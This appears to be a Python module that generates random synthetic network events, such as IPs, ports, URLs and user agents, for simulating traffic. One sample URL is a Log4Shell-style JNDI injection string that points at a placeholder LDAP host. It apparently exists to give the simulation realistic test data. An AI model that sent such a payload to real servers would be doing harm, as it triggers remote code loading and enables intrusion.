"""Mode 1 activity: a synthetic network event used when no scenario drives the profile."""

from __future__ import annotations

import random
from typing import Any

_URLS = (
    "/",
    "/index.php",
    "/login",
    "/api/v1/status",
    "/admin/config",
    "/cgi-bin/test.cgi",
    "/search?q=test",
    "/?x=${jndi:ldap://198.51.100.7:1389/a}",
)
_USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/118.0 Safari/537.36",
    "curl/8.4.0",
    "python-requests/2.31.0",
    "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/118.0",
)
_DST_PORTS = (80, 443, 22, 3389)


def synthetic_activity(rng: random.Random) -> dict[str, Any]:
    return {
        "src.ip": f"198.51.100.{rng.randint(1, 254)}",
        "dst.ip": f"10.10.50.{rng.randint(1, 254)}",
        "src.port": rng.randint(32768, 60999),
        "dst.port": rng.choice(_DST_PORTS),
        "proto": "tcp",
        "url": rng.choice(_URLS),
        "user_agent": rng.choice(_USER_AGENTS),
        "outcome": None,
        "cve": None,
    }
